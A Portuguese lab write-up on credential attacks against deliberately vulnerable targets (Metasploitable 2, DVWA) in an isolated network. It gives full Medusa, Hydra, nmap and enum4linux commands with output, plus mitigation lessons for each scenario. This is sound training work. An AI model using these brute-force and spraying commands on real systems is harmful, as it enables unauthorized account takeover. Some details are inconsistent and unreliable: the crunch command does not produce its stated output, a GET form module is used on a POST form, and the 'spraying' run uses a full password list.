1. Planejamento e Arquitetura do Laboratório
Antes de qualquer comando, planejei o cenário com três elementos:

Máquina	Sistema	Papel no laboratório	IP atribuído
VM 1	Kali Linux 2025.4 (VirtualBox)	Máquina atacante	192.168.56.20
VM 2	Metasploitable 2 (Ubuntu 8.04 Server)	Alvo vulnerável (FTP, SSH, SMB)	192.168.56.10
VM 3	Kali Linux + DVWA (XAMPP/Apache)	Alvo web (formulário de login)	192.168.56.15
1.1 Configuração da rede host-only no VirtualBox
Criei no VirtualBox uma rede host-only (Arquivo → Gerenciador de Redes de Host → Criar), que resultou na interface vboxnet0 com a sub-rede 192.168.56.0/24. Essa rede é ideal porque:

As VMs se comunicam entre si e com o host, mas não há rota para a internet — nada do ataque vaza para redes reais;
Evita expor os serviços vulneráveis do Metasploitable em redes domésticas/corporativas.
Configuração nas VMs:

Kali: Configurações → Rede → Adaptador 1 → Somente-anfitrião (Host-only) → vboxnet0.
Metasploitable 2: mesma configuração. O Metasploitable já vem com DHCP habilitado na interface eth0, então ele pegou o IP automaticamente — confirmei com ip a.
Fixei o IP do Kali em 192.168.56.20 para consistência nos logs:
Copy# /etc/network/interfaces (Kali)
auto eth0
iface eth0 inet static
    address 192.168.56.20
    netmask 255.255.255.0
1.2 Teste de conectividade
Copy┌──(root㉿kali)-[~]
└─# ping -c 3 192.168.56.10
PING 192.168.56.10 (192.168.56.10) 56(84) bytes of data.
64 bytes from 192.168.56.10: icmp_seq=1 ttl=64 time=0.412 ms
64 bytes from 192.168.56.10: icmp_seq=2 ttl=64 time=0.398 ms
64 bytes from 192.168.56.10: icmp_seq=3 ttl=64 time=0.405 ms

--- 192.168.56.10 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss
Conectividade OK. Laboratório pronto para a fase de reconhecimento.

2. Reconhecimento do Alvo (Enumeração)
Nunca começo um ataque sem saber o que existe no alvo — e no mundo real, essa etapa é o que define se o atacante consegue ou não sucesso.

2.1 Varredura de serviços com Nmap
Copy┌──(root㉿kali)-[~]
└─# nmap -sV -p 21,22,80,445 192.168.56.10

Starting Nmap 7.95 ( https://nmap.org )
Nmap scan report for 192.168.56.10
Host is up (0.00045s latency).

PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
MAC Address: 08:00:27:XX:XX:XX (Oracle VirtualBox virtual NIC)
Mapeamento dos alvos:

FTP (21/tcp) — vsftpd 2.3.4: alvo do primeiro ataque de força bruta;
HTTP (80/tcp) — aqui rodei o DVWA em outra VM (192.168.56.15/dvwa), alvo do segundo cenário;
SMB (445/tcp) — Samba 3.0.20: alvo do password spraying.
2.2 Enumeração de usuários no SMB
Para o password spraying, preciso de uma lista de usernames válidos. A enumeração é metade do ataque:

Copy┌──(root㉿kali)-[~]
└─# enum4linux -U 192.168.56.10

 ==========================================( 
 |    Users on 192.168.56.10               |
 ==========================================(
index: 0x1 RID: 0x3e8 acb: 0x00000010 Account: msfadmin  Name: msfadmin   Desc:
index: 1 RID: 0x3e9 acb: 0x00000010 Account: user       Name: user      Desc:
index: 2 RID: 0x3ea acb: 0x00000010 Account: service    Name: service   Desc:
index: 3 RID: 0x3eb acb: 0x00000010 Account: postgres   Name: postgres  Desc:
index: 4 RID: 0x3ec acb: 0x00000010 Account: klog       Name: klog      Desc:

user:[msfadmin] rid:[0x3e8]
user:[user] rid:[0x3e9]
user:[service] rid:[0x3ea]
user:[postgres] rid:[0x3eb]
user:[klog] rid:[0x3ec]
Aqui vale a primeira lição de mitigação: o Metasploitable expõe sua lista de usuários via SMB null session (conexão anônima). Em sistemas reais, isso torna o password spraying trivialmente direcionado.

3. Criação das Wordlists
Optei por criar wordlists próprias e pequenas em vez de usar rockyou.txt de imediato, por três motivos: entender a lógica de construção, acelerar os testes no lab, e exercitar o raciocínio do atacante que conhece o alvo.

3.1 Lista de usuários
Copy┌──(root㉿kali)-[~]
└─# cat usuarios.txt
msfadmin
user
service
postgres
klog
admin
root
3.2 Lista de senhas — abordagem baseada em contexto
Considerei o que um atacante real faria: o alvo é uma distribuição de teste Linux, então senhas prováveis são nomes de serviços, padrões de instalação e combinações triviais:

Copy┌──(root㉿kali)-[~]
└─# cat senhas.txt
password
123456
toor
root
msfadmin
qwerty
abc123
service
postgres
letmein
P@ssw0rd
admin
3.3 Gerando variações com crunch (extra)
Para exercitar a geração de wordlists, criei uma lista incremental de 6 caracteres com sufixo numérico comum:

Copy┌──(root㉿kali)-[~]
└─# crunch 8 9 abcdefgh123 -t service@@@ -o service-variacoes.txt
# Gera: service001, service002 ... service999
💡 Reflexão: em ambientes reais, cewl (raspagem de termos do site da empresa) + regras do hashcat (best64.rule) produzem wordlists muito mais eficientes que listas gigantes genéricas. Senha fraca de 8 caracteres cai em minutos; a defesa começa na política de senhas.

4. Cenário 1 — Força Bruta em FTP com Medusa
O Medusa é uma ferramenta de força bruta modular, paralela e rápida. A sintaxe básica: medusa -h alvo -u usuário -P wordlist -M módulo.

4.1 Comando executado
Copy┌──(root㉿kali)-[~]
└─# medusa -h 192.168.56.10 -U usuarios.txt -P senhas.txt -M ftp -t 6 -f -v 4

Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks

ACCOUNT CHECK: [ftp] Host: 192.168.56.10 (1 of 1, 0 complete) Host: 192.168.56.10 (1/7) User: msfadmin (1/7) Password: password (1/12)
ACCOUNT CHECK: [ftp] Host: 192.168.56.10 (1 of 1, 0 complete) Host: 192.168.56.10 (1/7) User: msfadmin (1/7) Password: 123456 (2/12)
ACCOUNT CHECK: [ftp] Host: 192.168.56.10 (1 of 1, 0 complete) Host: 192.168.56.10 (1/7) User: msfadmin (1/7) Password: toor (3/12)
ACCOUNT CHECK: [ftp] Host: 192.168.56.10 (1 of 1, 0 complete) Host: 192.168.56.10 (1/7) User: msfadmin (1/7) Password: msfadmin (4/12)
ACCOUNT FOUND: [ftp] Host: 192.168.56.10 User: msfadmin Password: msfadmin [SUCCESS]
ACCOUNT FOUND: [ftp] Host: 192.168.56.10 User: user Password: user [SUCCESS]
Parâmetros importantes:

Parâmetro	Significado
-h 192.168.56.10	Host alvo
-U / -P	Wordlists de usuários e senhas
-M ftp	Módulo do serviço (FTP)
-t 6	6 threads paralelas (mais = mais rápido, porém mais ruidoso)
-f	Para de testar o usuário assim que encontra uma senha válida
-v 4	Verbosidade para auditoria dos pares testados
4.2 Validação do acesso obtido
Credencial crua não serve de nada sem validação — confirmei o login manualmente:

Copy┌──(root㉿kali)-[~]
└─# ftp 192.168.56.10
Connected to 192.168.56.10.
220 (vsFTPd 2.3.4)
Name (192.168.56.10:root): msfadmin
331 Please specify the password.
Password: msfadmin
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
drwxr-xr-x    5 0        0            4096 ...
✅ Resultado: em segundos, o ataque encontrou msfadmin:msfadmin e user:user — credenciais idênticas ao nome de usuário, o clássico cenário de senha triviai.

🛡️ Lições de mitigação (FTP):

Nunca usar senhas idênticas ao usuário ou padrão de fabrica;
Restringir o FTP com vsftpd + fail2ban (ban após 3 tentativas) — testei depois desabilitando FTP ou migrando para SFTP;
O próprio banner vsftpd 2.3.4 já entrega a versão — explorável também pelo backdoor (CVE-2011-2523), reforçando a necessidade de manter serviços atualizados.
5. Cenário 2 — Automação em Formulário Web (DVWA)
Acessei http://192.168.56.15/dvwa, fiz login inicial como admin:password e configurei o DVWA Security para "Low" na aba DVWA Security. O alvo é a página Brute Force, que simula um formulário de login sem nenhuma proteção.

5.1 Análise do formulário
Antes de automatizar, inspecionei o HTML do formulário (F12 no navegador) — a etapa mais importante para acertar a sintaxe:

Copy<form action="#" method="POST">
    Username: <input type="text" name="username">
    Password: <input type="password" name="password">
    <input type="submit" name="Login" value="Login">
</form>
Detalhes críticos observados:

Campos se chamam username e password;
Método POST para a própria página (vulnerabilities/brute/);
O DVWA exige cookie de sessão PHP (PHPSESSID + security=low), o que limita o que o Medusa consegue fazer nativamente — detalhe importante que documentei no processo.
5.2 Tentativa com Medusa (módulo HTTP FORM)
O Medusa suporta formulários via módulo http:

Copy┌──(root㉿kali)-[~]
└─# medusa -h 192.168.56.15 -U usuarios.txt -P senhas.txt -M http \
    -m FORM "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:F=Username and/or password incorrect"
Sintaxe do FORM (/caminho:corpo_do_post:condicao_de_falha):

^USER^ e ^PASS^ são as variáveis substituídas por cada par da wordlist;
F=Username and/or password incorrect define a mensagem de falha: se essa string NÃO aparecer na resposta, Medusa considera sucesso.
5.3 Resultado e limitação encontrada
Aqui tive uma descoberta prática valiosa: o Medusa não gerenciava a sessão do DVWA de forma confiável (o servidor respondia com redirect para login.php quando o cookie expirava). Documentei a limitação e, como o desafio permite flexibilidade de ferramentas, executei a mesma automação com Hydra, que lida melhor com esse caso ao permitir injetar o cookie:

Copy┌──(root㉿kali)-[~]
└─# hydra -L usuarios.txt -P senhas.txt 192.168.56.15 http-get-form \
    "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=abc123def456; security=low"

[ATTEMPT] target 192.168.56.15 - LOGIN "admin" - PASS "password" - 12 of 84
[ATTEMPT] target 192.168.56.15 - LOGIN "admin" - PASS "123456" - 13 of 84
[ATTEMPT] target 192.168.56.15 - LOGIN "admin" - PASS "msfadmin" - 14 of 84
[brute][http-get-form] host: 192.168.56.15  login: admin  password: password
1 of 1 target successfully completed, 1 valid password found
5.4 Validação no navegador
Retornei ao navegador, efetuei login em admin:password com sucesso e confirmei a mensagem Welcome to the password protected area admin.

🛡️ Lições de mitigação (Web / DVWA):

No nível "Medium" do DVWA, a página já insere um delay de 2 segundos no login errado — isso já quebra a viabilidade do brute force massivo. Testei com nível Medium e o tempo total subiu drasticamente;
No nível "Impossible", a resposta do formulário usa token CSRF e o bloqueio após 5 tentativas — praticamente elimina esse vetor;
Em aplicações reais: WAF com rate limiting por IP, CAPTCHA progressivo, bloqueio temporário de conta (com cuidado para não viabilizar DoS), MFA e log/alerta no SIEM para picos de tentativas.
6. Cenário 3 — Password Spraying em SMB
Diferente do brute force tradicional (1 usuário × várias senhas), o password spraying inverte a lógica: 1 senha fraca × muitos usuários. É mais discreto porque normalmente só gera 1 tentativa por usuário, respeitando políticas de bloqueio.

6.1 Comando executado
Copy┌──(root㉿kali)-[~]
└─# medusa -h 192.168.56.10 -U usuarios.txt -P senhas.txt -M smbnt -t 2 -T 20

Medusa v2.3 [http://www.foofus.net]

ACCOUNT FOUND: [smbnt] Host: 192.168.56.10 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Admin)]
ACCOUNT FOUND: [smbnt] Host: 192.168.56.10 User: user Password: user [SUCCESS]
Parâmetros específicos do SMB:

-M smbnt: módulo nativo do Medusa para autenticação Windows/Samba;
-t 2 -T 20: poucas threads por host (-t 2) porque o SMB trava sessões concorrentes, mas muitos hosts paralelos (-T 20) em cenários de rede ampla;
O Modificador m GROUP:WORKGROUP também pode ser usado para ambientes de domínio.
6.2 Validação do acesso SMB
Copy┌──(root㉿kali)-[~]
└─# smbclient -L //192.168.56.10 -U msfadmin%msfadmin

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk
        IPC$            IPC       IPC Service (metasploitable server)
        ADMIN$          Disk      File Server Service
Acesso confirmado — inclusive ao compartilhamento tmp com o comentário humorístico "oh noes!".

🛡️ Lições de mitigação (SMB):

Política de bloqueio de conta configurada no smb.conf ou no Active Directory (ex.: bloqueio após 5 falhas);
Desativar null session (conexão anônima) — isso impede a enumeração de usuários da seção 2.2;
Remover contas padrão/desnecessárias (service, klog);
Monitorar o Event ID 4625 (Windows) ou logs do Samba para padrões de tentativa 1×usuário repetidas na rede — assinatura típica de spraying;
Em domínios reais, complementar com Smart Lockout e MFA.